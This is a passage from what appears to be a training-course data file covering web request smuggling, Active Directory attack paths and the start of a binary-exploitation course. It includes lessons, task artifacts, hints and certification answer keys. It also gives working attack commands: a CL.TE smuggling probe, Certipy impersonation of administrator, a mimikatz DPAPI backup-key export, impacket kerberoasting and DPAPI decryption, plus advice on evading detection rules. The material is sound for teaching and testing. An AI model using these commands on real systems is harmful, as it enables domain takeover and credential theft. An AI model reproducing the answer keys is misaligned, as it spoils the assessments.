          "Take that many following bytes and decode them from hex to ASCII — the dotted class name.",
        ],
        xp: 130,
        minutes: 35,
      },
      {
        id: "WEB-407-L3",
        idx: 3,
        title: "Request Smuggling and OAuth/OIDC Misuse",
        brief: "Compute byte-exact smuggled requests and audit OAuth flows for token-handling misuse.",
        theory: [
          {
            type: "p",
            text: "Request smuggling is a disagreement about where a message ends. When a front-end proxy and the back-end server parse the same request differently — one trusting the Content-Length header, the other the chunked framing — bytes you send get reinterpreted as the start of the next request on the connection. The exploitation is byte-exact: your prefix must be counted to the byte, because the front-end's length header decides how much of your body survives as queue for the next victim.",
          },
          {
            type: "table",
            head: ["Desync class", "Front-end framing", "Back-end framing", "Classic use"],
            rows: [
              ["CL.TE", "Content-Length", "Transfer-Encoding chunked", "prefix the next request"],
              ["TE.CL", "Transfer-Encoding chunked", "Content-Length", "capture the next request body"],
              ["TE.TE", "Transfer-Encoding, obfuscated", "Transfer-Encoding, parsed", "bypass front-end normalization"],
              ["CL.CL", "two Content-Length values", "first or second wins", "legacy parser differential"],
            ],
          },
          {
            type: "code",
            lang: "http",
            caption: "The classic CL.TE probe",
            code: `POST / HTTP/1.1
Host: booking.nordwind.test
Content-Type: application/x-www-form-urlencoded
Content-Length: 6
Transfer-Encoding: chunked

0

G`,
          },
          {
            type: "p",
            text: "Walk the bytes of that probe: the terminating zero-length chunk with its two CRLF pairs is five bytes on the wire — the zero digit plus four control characters — and the letter that follows is the sixth. The front-end, trusting the length header, consumes exactly those six bytes as the body; the back-end, reading chunks, ends the body at the zero chunk, leaving the trailing letter queued as the beginning of the next request on the connection. A victim request that reuses the connection is prefixed with your byte, and the differential response is the proof.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the prefix chosen for this engagement's diff probe",
            code: `Artifact — the smuggled prefix chosen for the diff probe, written
exactly as it sits on the wire. Each two-character escape below is
a single byte, and the header stub runs to its last character (task
data):

GET / HTTP/1.1\\r\\nX-OFF: y`,
          },
          {
            type: "p",
            text: "OAuth and OIDC misuse is the same trust-differential game one layer up. The implicit flow hands tokens to the URL fragment where any injected script reads them; weak redirect validation lets an authorization code travel to attacker infrastructure; a missing state parameter opens cross-site request forgery on the consent step. The operator's checklist is short and ordered: which grant, how the code travels, whether the redirect is an exact match, and whether state survives the round trip.",
          },
          {
            type: "callout",
            tone: "warn",
            title: "Never smuggle blind into production traffic",
            text: "Desyncs poison shared connections — the victim whose request your prefix corrupts may be a real user. Probe with your own client on a controlled connection, confirm the differential once, and revert immediately.",
          },
          {
            type: "list",
            items: [
              "Fix the desync class first — it dictates where your bytes end up",
              "Count the terminator bytes and the prefix bytes before touching the wire",
              "Diff responses on a controlled connection, never across live victims",
              "For OAuth: grant type, redirect matching, token placement, state handling — in that order",
            ],
          },
        ],
        task: {
          prompt: `Using the smuggled prefix exactly as displayed in this lesson's theory, compute the Content-Length value that makes the front-end consume the terminating zero-length chunk and the prefix together, while the chunk-parsing back-end stops at the terminator and queues the prefix for the next connection. Reply with the header value.`,
          format: "A single integer.",
          example: "e.g. 31",
        },
        answer: {
          type: "input",
          accepted: ["29"],
          explain:
            "The terminator occupies five bytes — the zero digit and its two CRLF pairs — and the prefix is twenty-four bytes: fourteen for the request line, two for the escape pair, and eight for the header stub. The front-end must account for both parts in its length header, which lands on twenty-nine. Any smaller value truncates the prefix; any larger value swallows the victim's first byte.",
        },
        hints: [
          "The terminating zero-length chunk and its two CRLF pairs occupy five bytes on the wire.",
          "Count the prefix character by character, treating each two-character escape pair as a single byte.",
          "The header value is the five terminator bytes plus the prefix length — no other bytes belong in it.",
        ],
        guidewalk: [
          "Count the bytes of the terminating zero-length chunk including both CRLF pairs.",
          "Count the prefix bytes, counting each escape pair as one byte.",
          "Add the two counts — the sum is the value the front-end's length header must carry.",
        ],
        xp: 140,
        minutes: 40,
      },
      {
        id: "WEB-407-L4",
        idx: 4,
        title: "Capstone: Auditing the Nordwind Booking Application",
        brief: "Chain bundle recon, probe evidence and WAF classification into one exposure count.",
        theory: [
          {
            type: "p",
            text: "The capstone audit runs the whole course against one synthetic target: the Nordwind booking application at booking.nordwind.test, a JavaScript-heavy front end with a documented API, an undocumented edge, and a WAF in front of it all. Four artifact groups feed the engagement — the chunk map from the bundle, the published route documentation, controlled probe results, and the WAF policy. The operator's deliverable is a single combined count: what is silently exposed plus what the WAF fails to stop.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 1 — endpoints discovered in the JavaScript chunks",
            code: `/api/session             /api/search              /api/booking
/api/booking/history     /api/profile             /api/payment/methods
/api/room/availability   /api/admin/stats         /api/admin/vouchers
/api/export/reservations /internal/price-sync     /internal/audit-flush
/debug/keys`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 2 — routes in the published documentation portal",
            code: `/api/search              /api/booking            /api/profile
/api/payment/methods      /api/room/availability  /api/session`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 3 — controlled probe results (unauthenticated GET, no key header)",
            code: `/api/booking/history       401 Unauthorized
/api/admin/stats            200 OK
/api/admin/vouchers         200 OK
/api/export/reservations    200 OK
/internal/price-sync        200 OK
/internal/audit-flush       403 Forbidden
/debug/keys                 200 OK`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 4 — the WAF policy in front of the application (excerpt)",
            code: `BW-110   SQL keywords in query and body        raw string match
BW-120   script tag patterns in parameters     raw string match
BW-130   traversal sequences in paths          raw string match
BW-140   tool and command names in headers     raw string match
BW-210   tokenized injection analysis          structural analysis
BW-220   encoding-normalization anomalies      structural analysis
BW-230   aggregate inbound threat scoring      structural analysis`,
          },
          {
            type: "p",
            text: "The encoding bypass defeats the string-match tier and nothing else. The application's own JSON parser resolves unicode escapes after the WAF has already scanned the raw bytes, so a keyword assembled from escapes sails past the four raw-match rules — while the structural rules that normalize and tokenize before matching still see the attack for what it is. The audit's final number chains both halves: silently exposed endpoints, plus defeated rules.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Exposure findings need provenance",
            text: "A silent endpoint is only a finding when you can prove reachability and impact — the probe table is your evidence, and the report cites each route with its response code and the artifact that discovered it. Keep probes read-only and rate-limited; the WAF's own logs are part of the blue team's telemetry.",
          },
          {
            type: "list",
            items: [
              "Deduplicate the chunk map against the documentation before judging exposure",
              "An endpoint counts as silently exposed only with a successful unauthenticated probe",
              "Classify WAF rules by matching strategy, not by rule identifier",
              "Chain the counts into one exposure statement the client can act on",
            ],
          },
        ],
        task: {
          prompt: `From the four artifacts in this lesson's theory, report the combined total: the endpoints that appear in the bundle but not in the documentation and answered a successful unauthenticated probe, plus the policy rules the encoding bypass defeats.`,
          format: "A single integer.",
          example: "e.g. 13",
        },
        answer: {
          type: "input",
          accepted: ["9"],
          explain:
            "Seven endpoints are undocumented, and five of them answered a successful status without credentials — the admin statistics and voucher routes, the reservation export, the internal price sync and the debug key endpoint. Of the seven policy rules, the four raw string-match tiers fall to the encoding bypass while the structural analyzers hold. Five exposed endpoints plus four defeated rules make the combined exposure total nine.",
        },
        hints: [
          "Start by removing every documented route from the bundle map; what remains is the undocumented set.",
          "Of the undocumented routes, keep only the ones whose probe returned a successful status without a key header.",
          "For the policy, count only the rules whose matching strategy is a raw string match — the structural analyzers survive the bypass. Then add the two counts.",
        ],
        guidewalk: [
          "Diff the bundle endpoint list against the documentation list.",
          "Filter the undocumented routes by their unauthenticated probe results.",
          "Classify each policy rule by matching strategy and count the string-match tier.",
          "Add the exposed-endpoint count and the defeated-rule count.",
        ],
        xp: 160,
        minutes: 45,
      },
    ],
    assessment: {
      title: "WEB-407 Certification Check",
      questions: [
        {
          q: "Why do automated scanners routinely miss second-order injection?",
          options: [
            "The payload must travel inside a JSON body",
            "The dangerous sink fires on a later request, far from the request that stored the payload",
            "It only exists in stored procedures with definer rights",
            "It requires the session cookie to be marked secure",
          ],
        },
        {
          q: "In a CL.TE desync, how do the two devices disagree?",
          options: [
            "The front-end frames the body by Content-Length while the back-end frames it as chunked",
            "The front-end strips chunked encoding while the back-end demands Content-Length",
            "Both devices honor whichever header arrives last in the raw request",
            "Neither device reads the body, so bytes spill into the next connection",
          ],
        },
        {
          q: "What makes the OAuth implicit flow dangerous for browser applications?",
          options: [
            "It forces a client secret into public JavaScript",
            "It refuses to work without a client-side TLS terminator",
            "Access tokens land in the URL fragment where scripts and history can read them",
            "It silently upgrades to the code flow with PKCE",
          ],
        },
        {
          q: "In deserialization gadget hunting, why does the target's own classpath decide what is possible?",
          options: [
            "The gadget code must already exist inside the target runtime for the forged object graph to reach it",
            "The runtime refuses unsigned classes loaded from the wire",
            "The payload embeds complete class files that the loader must compile",
            "The garbage collector must pin the chain for it to fire",
          ],
        },
        {
          q: "A WAF rule that raw string-matches SQL keywords in the body is most reliably bypassed by...",
          options: [
            "Repeating the payload rapidly until the engine rate-limits itself",
            "Encoding the payload so the backend decodes it only after inspection, in a form the rule never normalizes",
            "Padding the body past the inspection limit with trailing whitespace",
            "Downgrading the request line so the rule set does not attach",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "The sink fires on a later request that reads the stored value, so request-response pairing sees nothing." },
        { idx: 0, why: "The front-end trusts the length header while the back-end reads chunks — the disagreement is the whole vulnerability." },
        { idx: 2, why: "Fragment-delivered tokens are readable by any injected script and linger in history — the reason the flow is deprecated." },
        { idx: 0, why: "A gadget chain is a path through code that already exists on the target; nothing is shipped inside the payload itself." },
        { idx: 1, why: "Post-inspection decoding defeats raw string matches while structural tokenizing rules still normalize and catch the payload." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "NET-306",
    code: "NET-306",
    title: "Advanced AD Attack Paths",
    level: "insane",
    summary:
      "CRTO-grade Active Directory operations: Kerberos delegation and ticket forgery decisions, ADCS template triage, cross-forest trust abuse, DPAPI at domain scale, and reading the blue team's telemetry before it reads you — closed by a full forest-compromise narrative.",
    hours: 8,
    lessons: [
      {
        id: "NET-306-L1",
        idx: 1,
        title: "Kerberos Deep Abuse: Delegation Tiers and Ticket Forgery",
        brief: "Choose between delegation abuse and ticket forgery with key material and SIDs in hand.",
        theory: [
          {
            type: "p",
            text: "You already know Kerberoasting and pass-the-hash — advanced AD work is about choosing between forgeries and delegations with the precision of a chess engine. Delegation configurations decide whose tickets a server may carry; ticket forgery decides what you can mint outright when a key is in hand. Every decision reduces to two artifacts: which long-term keys you hold, and which delegation properties the domain exposes.",
          },
          {
            type: "table",
            head: ["Delegation tier", "Configuration marker", "What it grants an attacker"],
            rows: [
              ["unconstrained", "trusted-for-delegation flag on the account", "every authenticating user's ticket-granting ticket cached on the host"],
              ["constrained", "the allowed-to-delegate service list", "the protocol-transition and proxy pair into the listed services"],
              ["resource-based", "the allowed-to-act property on the target object", "a machine account you control impersonates users to the target"],
              ["none", "no markers at all", "forge instead — held keys decide the ticket class"],
            ],
          },
          {
            type: "p",
            text: "Ticket forgery is a decision tree over key material. Hold the ticket-granting service's key and you mint arbitrary ticket-granting tickets — the golden class, domain-wide. Hold only a service's long-term key and you mint that service's tickets with a fully authored privilege attribute certificate — the silver class. Diamond and sapphire variants refine the same idea by decrypting a legitimate ticket, editing the privilege data and re-signing, which keeps the encryption metadata native and survives more validation stacks. The tree's root question never changes: which keys are in your pocket right now?",
          },
          {
            type: "table",
            head: ["Forgery class", "Key required", "Scope"],
            rows: [
              ["golden ticket", "the ticket-granting service account key", "any user, any service, domain-wide"],
              ["silver ticket", "a target service's long-term key", "the one service, privilege data fully authored"],
              ["diamond ticket", "the ticket-granting key plus a valid ticket", "edited privilege data with native encryption metadata"],
              ["sapphire ticket", "the ticket-granting key plus the self-service pair", "legitimate user context with edited claims"],
            ],
          },
          {
            type: "p",
            text: "SIDs are the domain's grammar. A principal's objectSid is the domain identifier joined to its relative identifier — machine accounts, users and groups differ only in that final number, and RIDs below one thousand are reserved for builtins. Every forgery, delegation write and ACL abuse needs a full SID at some point, and composing one correctly from its two halves is a per-engagement certainty, not a nicety. The resource-based delegation attack is the canonical example: the property you write onto a target stores the SID of a machine account you control, not its name.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The enumeration workflow before any ticket request",
            code: `# inventory delegation exposure (PowerView-style)
Get-DomainUser -TrustedToAuth | select samaccountname,msds-allowedtodelegateto
Get-DomainComputer -Unconstrained | select dnshostname

# request a service ticket and inspect the encryption type
impacket-GetUserSPNs -dc-ip 10.10.10.33 NORDWIND.TEST/svc-audit -request

# compose principals: SIDs are domain prefix plus relative identifier
rpcclient -U NORDWIND.TEST/j.fischer 10.10.10.33 -c 'queryuser WKS-14$'`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — two command outputs captured on the engagement",
            code: `Artifact — outputs captured while staging the resource-based
delegation attack (task data):

*Evil-WinRM* PS> Get-DomainSID
S-1-5-21-1275210071-4237402308-3875826504

rpcclient $> queryuser WKS-14$
        User Name   :   WKS-14$
        Full Name   :   WKS-14$
        ...
        User Rid    :   1609
        Group Rid   :   513`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Every forgery request is a telemetry event",
            text: "Forged tickets are indistinguishable from real ones at the service, but the KDC sees everything you request. The pass-the-ticket class moves evidence into memory and out of logs — the forgery class generates its own requests, and every one of them is an event the blue team can correlate. Prefer the forgery you can justify, and never mint a ticket for a nonexistent account on a monitored domain.",
          },
          {
            type: "list",
            items: [
              "Enumerate delegation markers before requesting anything from the KDC",
              "Match held keys to forgery classes before writing exploit code",
              "Compose SIDs as domain prefix plus relative identifier, verifying with a lookup",
              "Treat every ticket request as logged — because it is",
            ],
          },
        ],
        task: {
          prompt: `Compose the full objectSid of the machine account you control, using the two command outputs captured in this lesson's theory — the domain identifier from the first, the relative identifier from the second. Reply with the complete SID string.`,
          format: "The full SID, in standard dashed notation.",
          example: "e.g. S-1-5-21-1111111111-2222222222-3333333333-513",
        },
        answer: {
          type: "input",
          accepted: ["S-1-5-21-1275210071-4237402308-3875826504-1609"],
          explain:
            "The first output gives the domain identifier, and the machine account's relative identifier — the field labeled User Rid in the second output — appends to it with a dash. Machine accounts are principals like any other, so this composed SID is exactly what the resource-based delegation property expects when you write your controlled machine account onto a target computer object.",
        },
        hints: [
          "The domain identifier and the account's relative identifier are the two halves; a dash joins them.",
          "The relative identifier is the decimal field labeled User Rid in the account query, not the group field.",
          "Write the domain prefix, a dash, then the relative identifier — nothing between the numbers but dashes.",
        ],
        guidewalk: [
          "Copy the domain identifier from the domain SID output.",
          "Read the machine account's relative identifier from the query output.",
          "Join the two with a dash to compose the full objectSid.",
        ],
        xp: 130,
        minutes: 30,
      },
      {
        id: "NET-306-L2",
        idx: 2,
        title: "ADCS Attack Surface: ESC Triage at Scale",
        brief: "Apply the certificate-template checklist to a full inventory and count what is abusable.",
        theory: [
          {
            type: "p",
            text: "Active Directory Certificate Services turns certificate enrollment into an authentication path, and misconfigured templates turn that path into domain compromise. The ESC taxonomy — escalation templates one through eight in the community numbering — is really a checklist of template and CA settings that combine into impersonation. Advanced triage is applying that checklist to a full template inventory at speed: one pass, every condition, every template marked abusable or not.",
          },
          {
            type: "table",
            head: ["ESC pattern", "Core misconfiguration", "Abuse primitive"],
            rows: [
              ["first pattern", "enrollee supplies subject plus client-auth EKU", "certify as any user, authenticate as them"],
              ["any-purpose and agent patterns", "any-purpose or enrollment-agent EKUs", "request on behalf of others, chain enrollment"],
              ["template-control pattern", "write access to the template object itself", "edit a safe template into a dangerous shape"],
              ["CA-object and relay patterns", "control of PKI objects or a relayable enrollment endpoint", "approve requests or relay authentication to the CA"],
            ],
          },
          {
            type: "p",
            text: "The first pattern is the workhorse and the one worth drilling to reflex: a template that lets the enrollee name the subject, enables client authentication, requires no manager approval and no authorized signatures, and grants enrollment rights to a standard user. Any single failing condition closes the door — which is exactly why the triage is a five-column walk down the inventory, not a judgement call. Walk the columns in the same order every time and the inventory collapses quickly.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The enumeration and abuse workflow (Certipy-style)",
            code: `# enumerate the CA and its templates
certipy find -u j.fischer@nordwind.test -p '...' -dc-ip 10.10.10.33 -stdout

# the raw view operators fall back to
certutil -CATemplates -config "CA01.nordwind.test\\Nordwind-Issuing-CA"

# abuse once a template passes every condition
certipy req -u j.fischer@nordwind.test -ca Nordwind-Issuing-CA \\
  -template NWRK-Workstation -upn administrator@nordwind.test`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the template inventory from the client's issuing CA",
            code: `Artifact — certificate template inventory. A template matches the
first ESC pattern only when every one of the five conditions holds:
client-authentication EKU, no manager approval, no authorized
signatures, standard-user enrollment rights, enrollee-supplied
subject (task data):

Template                    ClientAuth  Approval  Signatures  StdEnroll  SubjectSupply
User                        yes         no        none        yes        no
Machine                     yes         no        none        yes        no
WebServer                   no          no        none        yes        yes
KerberosAuthentication      yes         no        none        admins     no
CodeSigning                 no          yes       none        yes        no
DomainController            yes         no        none        admins     no
Exchange Enrollment Agent   no          yes       one         agents     no
NWRK-Workstation            yes         no        none        yes        yes
NWRK-UserVPN                yes         no        none        yes        yes
NWRK-TempStaff              yes         no        none        yes        yes
NWRK-BadgeSync              yes         no        none        yes        yes
NWRK-Smartcard              yes         yes       one         yes        no`,
          },
          {
            type: "callout",
            tone: "info",
            title: "Certificates outlive passwords",
            text: "Certificate-based authentication sidesteps password resets entirely: a credential minted from a template outlives the password of the user it impersonates. The blue team's countermove is auditing template writes — which is why write access to a template object is as dangerous as any misconfiguration in the inventory itself.",
          },
          {
            type: "list",
            items: [
              "Walk the five columns in the same order every time; elimination is faster than confirmation",
              "Custom templates deserve the first look, not the last",
              "Approval and signature requirements are hard stops — no chaining past them inside this pattern",
              "Record the failing condition for every non-abusable template; the report needs the negative results too",
            ],
          },
        ],
        task: {
          prompt: `Apply the five first-pattern conditions to the template inventory in this lesson's theory. How many templates are directly abusable — every condition met, none failing? Reply with the count.`,
          format: "A single integer.",
          example: "e.g. 2",
        },
        answer: {
          type: "input",
          accepted: ["4"],
          explain:
            "Only the four custom NWRK templates pass every condition: client-authentication EKU, no manager approval, no authorized signatures, standard-user enrollment rights and enrollee-supplied subject names. Every builtin fails at least one column — the user and machine templates lack subject supply, the web-server template lacks the client EKU, and the smartcard, enrollment-agent and signing templates demand approval or signatures.",
        },
        hints: [
          "Walk the columns in elimination order: subject supply first, then the EKU, then approval and signatures, then enrollment rights.",
          "The default user-facing templates fail on the subject-supply column alone — cross them off immediately.",
          "Every surviving template on this inventory is a custom one; the builtins all fail somewhere.",
        ],
        guidewalk: [
          "Take the inventory one row at a time, checking the five conditions in a fixed order.",
          "Eliminate every template that fails any single condition.",
          "Count the rows where all five conditions hold — the custom-template block is where they cluster.",
        ],
        xp: 130,
        minutes: 35,
      },
      {
        id: "NET-306-L3",
        idx: 3,
        title: "Cross-Forest Trusts, DPAPI and Hunting the Blue Team",
        brief: "Cross trusts, unlock DPAPI at domain scale, and audit your plan against deployed detections.",
        theory: [
          {
            type: "p",
            text: "The forest is the real boundary, and trusts are its doors. Forest trusts authenticate across with filtering; external trusts quarantine SIDs; shortcut trusts shorten paths an operator can ride in reverse. Past the trust, DPAPI guards every cached secret in user profiles, and the domain-wide backup key opens all of it at once. The advanced discipline is doing all of this while reading the defenders' telemetry — because every move you make writes an event somewhere.",
          },
          {
            type: "table",
            head: ["Telemetry", "What the blue team sees", "Operator countermove"],
            rows: [
              ["ticket requests with the legacy RC4 etype", "the kerberoasting signature in the service-ticket event", "request the AES etype where the account supports it"],
              ["directory replication events", "the replication attack against sensitive objects", "replicate narrowly, once, from a justified context"],
              ["attribute writes on computer objects", "resource-based delegation planting", "stage the write for the final push, never for recon"],
              ["certificate template modifications", "CA configuration changes", "prefer enrollment abuse over template edits"],
            ],
          },
          {
            type: "p",
            text: "DPAPI is the quiet jackpot. Every browser-stored credential and saved session key in a user profile is sealed under a masterkey, and masterkeys unlock three ways: the user's password material, the user's key cache, or the domain backup key the CA holds for exactly this recovery purpose. With domain-level access, exporting the backup key turns every profile on every workstation into an offline decryption exercise — no passwords, no further logins, no footprint on the hosts themselves.",
          },
          {
            type: "code",
            lang: "bash",
            caption: "The DPAPI unlock workflow at domain scale",
            code: `# export the domain-wide recovery material
lsadump::backupkeys /system:DC01.nordwind.test /export:true

# unlock a masterkey with the exported pvk
impacket-dpapi masterkey -file 1b83c2e9-....mk -pvk backup.pvk -sid S-1-5-21-...-1106

# decrypt a credential blob once the masterkey opens
impacket-dpapi credential -file blob.bin -key <recovered-masterkey>`,
          },
          {
            type: "p",
            text: "Now the hunting part: detection rules are public patterns, and reading them tells you which of your planned actions generate a match. The artifact below is a deployed rule set in Sigma-style notation — six rules, each keyed to an event source and a discriminator. Cross any action plan against it before execution and the engagement splits cleanly into loud steps, quiet steps, and steps you must re-engineer before touching the domain.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Task data — the client's deployed detection rules",
            code: `Artifact — deployed detection rules, from the client's
detection-engineering repository (task data):

R1  AS-REP roast          Event 4768, ticket etype 0x17, preauth-not-required account
R2  Kerberoast RC4        Event 4769, ticket etype 0x17, service ticket request
R3  Replication attack    Event 4662, replication of directory changes on a naming context
R4  Delegation plant      Event 5136, the allowed-to-act property modified on an object
R5  Backup-key export     Event 4662, replication of the domain DPAPI backup key object
R6  Template tamper       Event 5136, certificate template object modified in the configuration partition`,
          },
          {
            type: "callout",
            tone: "opsec",
            title: "The quiet path is chosen, not found",
            text: "Actions that never request tickets, never replicate, and never write directory objects — harvesting cached tickets, replaying already-forged material at services — leave the deployed rules cold. Spend your loud budget where it buys the most, and brief the client on every noisy step you did take.",
          },
          {
            type: "list",
            items: [
              "Pull the detection repo or ask for the rule set — assume it exists even if nobody shows you",
              "Classify each planned action by the event source it must trigger",
              "Check trust-level SID filtering before building any SID-history payload",
              "Prefer reading cached material over requesting new material",
            ],
          },
        ],
        task: {
          prompt: `Cross the planned actions below against the detection rules shipped in this lesson's theory. How many of the actions generate telemetry the deployed rules will catch?

Planned actions:
- request a ticket for an account configured without pre-authentication
- request a service ticket encrypted with the legacy RC4 etype for a service principal name
- replicate the hash material of the ticket-granting account from a domain controller
- write the resource-based constrained delegation property on a member server object
- replicate the domain DPAPI backup key from a domain controller
- change the key-usage list on a certificate template in the configuration partition
- harvest tickets cached on a print server configured for unconstrained delegation
- authenticate laterally with a forged ticket whose group memberships were edited`,
          format: "A single integer.",
          example: "e.g. 5",
        },
        answer: {
          type: "input",
          accepted: ["6"],
          explain:
            "Six of the eight actions map straight onto a deployed rule: the pre-auth ticket request trips the AS-REP rule, the RC4 service ticket the kerberoast rule, the ticket-granting replication and the backup-key replication both trip replication events, the delegation property write its attribute rule, and the template edit the configuration-change rule. Harvesting cached tickets from a member server and authenticating with already-forged material generate no events any of these rules match.",
        },
        hints: [
          "Map each action to the event it must generate: a ticket request with a specific etype, a directory replication, or a write to a directory object.",
          "The rules key on ticket requests with the legacy etype, on replication of sensitive objects, and on attribute and template writes.",
          "Reading cached material on a member server and authenticating with material you already forged are the actions that leave these rules cold.",
        ],
        guidewalk: [
          "For each action, name the event source it necessarily triggers.",
          "Match that event against the six deployed rules.",
          "Count the actions with at least one matching rule — the passive, already-forged-material steps will not match.",
        ],
        xp: 140,
        minutes: 40,
      },
      {
        id: "NET-306-L4",
        idx: 4,
        title: "Capstone: A Forest Compromise Narrative",
        brief: "Read a BloodHound-style graph, delegation inventory and trust table as one compromise narrative.",
        theory: [
          {
            type: "p",
            text: "The capstone assembles the whole course into one narrative: a foothold through a service account, a graph-driven climb, delegation as the multiplier, and a trust crossing at the peak. The artifacts are what a graph collection actually hands you — an edge list rooted at the owned principal, a delegation and session inventory, and the trust table for the crossing decision. The deliverable is a two-hop reachability count that decides whether the engagement continues or escalates.",
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 1 — collected graph edges, rooted at the owned principal",
            code: `NORDWIND.TEST\\j.fischer (compromised service account):

(j.fischer)      -MemberOf->            (Helpdesk-Staff)       [group]
(j.fischer)      -MemberOf->            (Legacy-Admins)        [group]
(j.fischer)      -GenericAll->          (WKS-14$)              [computer]
(j.fischer)      -WriteOwner->          (svc-intranet)         [user]
(Helpdesk-Staff) -GenericAll->          (APP-01$)              [computer]
(Helpdesk-Staff) -ForceChangePassword-> (m.weber)              [user]
(Legacy-Admins)  -MemberOf->            (Server-Ops)           [group]
(Legacy-Admins)  -AllowedToDelegate->   (SQL-02$)              [computer, constrained mssql]
(Server-Ops)     -GenericAll->          (FILE-01$)             [computer]
(m.weber)        -MemberOf->            (Database-Maintainers) [group]`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 2 — delegation and session inventory (companion collection)",
            code: `WKS-14$        active interactive sessions: a.ricci
svc-intranet   constrained delegation (proxy) to cifs/FILE-02$
APP-01$        no delegation, no privileged sessions recorded`,
          },
          {
            type: "code",
            lang: "text",
            caption: "Artifact 3 — trust table for the crossing decision",
            code: `NORDWIND.TEST  --forest trust (transitive, SID filtering on)-->   MERIDIAN.HEALTH
NORDWIND.TEST  --external trust (non-transitive, quarantined)---->  LEGACY-SUPPLY`,
          },
          {
            type: "p",
            text: "Read the graph level by level. The first hop from the owned principal lands on two groups and two non-group principals; the second hop spreads through group edges, through control of the workstation, and through the delegation inventory's session and proxy rows. Groups carry the path but are not themselves targets — the count that matters is distinct computers and users, deduplicated, because that number is what the client's containment team must invalidate before the story ends.",
          },
          {
            type: "callout",
            tone: "opsec",
            title: "Graph reachability is a planning artifact",
            text: "Nothing in this narrative touches a production system. The discipline is deciding, from collected data alone, how far the blast radius already extends before you take a single further action — every edge in the count is a finding the containment team must cut.",
          },
          {
            type: "list",
            items: [
              "Walk outward from the owned principal one edge at a time, tracking hop depth",
              "Group memberships extend paths but do not count as principals",
              "Merge the delegation inventory's sessions and proxy targets into the same hop count",
              "Deduplicate across edges before counting — two paths to one principal is one exposure",
            ],
          },
        ],
        task: {
          prompt: `From the owned principal named in artifact one of this lesson's theory, walk the graph edges and the delegation inventory together. How many distinct computers and users — groups excluded entirely, each principal counted once regardless of how many edges reach it — are reachable within two hops?`,
          format: "A single integer.",
          example: "e.g. 4",
        },
        answer: {
          type: "input",
          accepted: ["7"],
          explain:
            "The first hop reaches the workstation and the svc-intranet account. The second hop adds the app server and m.weber through the helpdesk group, the SQL server through the legacy group's constrained delegation, a.ricci through the interactive session on the workstation, and the file server through svc-intranet's proxy target. That is two principals on the first hop and five on the second — seven distinct computers and users, groups excluded and every principal counted once.",
        },
        hints: [
          "Level one: the two groups do not count, but the two principals the owned account directly controls do.",
          "Level two: take one edge from every level-one node, including the groups, and fold the delegation inventory's session and proxy rows into the same level.",
          "Deduplicate across all edges before counting — the workstation's session user and the proxy target both surface at level two.",
        ],
        guidewalk: [
          "List everything one edge from the owned principal, separating groups from principals.",
          "Expand one more edge from each of those nodes, folding in the inventory's sessions and proxy targets.",
          "Drop the groups and deduplicate the computers and users across both levels.",
          "Count the remaining principals.",
        ],
        xp: 160,
        minutes: 45,
      },
    ],
    assessment: {
      title: "NET-306 Certification Check",
      questions: [
        {
          q: "What separates a golden ticket from a silver ticket?",
          options: [
            "A golden ticket is signed with a service account's key; a silver ticket with the domain's ticket-granting key",
            "A golden ticket is forged with the ticket-granting service's key and works domain-wide; a silver ticket targets one service",
            "A golden ticket must be presented over UDP; a silver ticket over TCP",
            "A golden ticket includes a privilege attribute certificate; a silver ticket omits it entirely",
          ],
        },
        {
          q: "Which condition is the linchpin of the first ESC certificate template pattern?",
          options: [
            "The enrollee may supply an arbitrary subject name on a template that also enables client authentication",
            "The template publishes its revocation list over an unauthenticated web endpoint",
            "The template grants a validity period longer than the domain policy allows",
            "The template requires approval by a certificate manager before issuance",
          ],
        },
        {
          q: "Resource-based delegation abuse hinges on writing which value to the target computer object?",
          options: [
            "The trusted-for-delegation bit in its account-control flags",
            "A fresh service principal name that aliases the machine to the domain",
            "The SID of an attacker-controlled machine account into the allowed-to-act property",
            "The tier-zero group into its primary group identifier",
          ],
        },
        {
          q: "Why does the exported domain DPAPI backup key matter to an operator holding domain-admin level access?",
          options: [
            "It re-signs Kerberos tickets so strict validation passes",
            "It decrypts any user masterkey in the domain, unlocking cached secrets at scale",
            "It rotates every user's password at next logon",
            "It exports certificate templates together with their private keys",
          ],
        },
        {
          q: "Which event signature most directly betrays a kerberoasting session against a legacy-etype service account?",
          options: [
            "Service ticket requests logged with a legacy reversible encryption type",
            "Directory replication of the partial attribute set",
            "A burst of anonymous LDAP binds against a global catalog",
            "Interactive logons from a nonexistent workstation name",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "The ticket-granting key mints any ticket for any service; a service key confines you to that one service with authored privilege data." },
        { idx: 0, why: "Subject supply plus a client-authentication EKU lets the enrollee certify as any user — the impersonation core of the pattern." },
        { idx: 2, why: "The allowed-to-act property stores the SID of a machine account the attacker controls, enabling the impersonation pair against the target." },
        { idx: 1, why: "The backup key opens every masterkey in the domain, turning cached browser and profile secrets into offline decryption work." },
        { idx: 0, why: "Service-ticket requests logged with the legacy reversible etype are the textbook kerberoasting signature in the ticket service event." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
  {
    slug: "BIN-305",
    code: "BIN-305",
    title: "Advanced Binary Exploitation",
    level: "insane",
    summary:
      "An OSED-grade capstone for the binary path: exploitation planning under the full modern mitigation stack, the pwntools operator workflow, arbitrary-write primitives across glibc generations, and one-gadget and file-structure finishers — closed by an end-to-end takeover of a synthetic appliance daemon.",
    hours: 8,
    lessons: [
      {
        id: "BIN-305-L1",
        idx: 1,
        title: "The Mitigation Reality: Planning Under NX, PIE, Canary and Full RELRO",
        brief: "Choose an exploitation strategy that survives the full modern defense stack.",
        theory: [
          {
            type: "p",
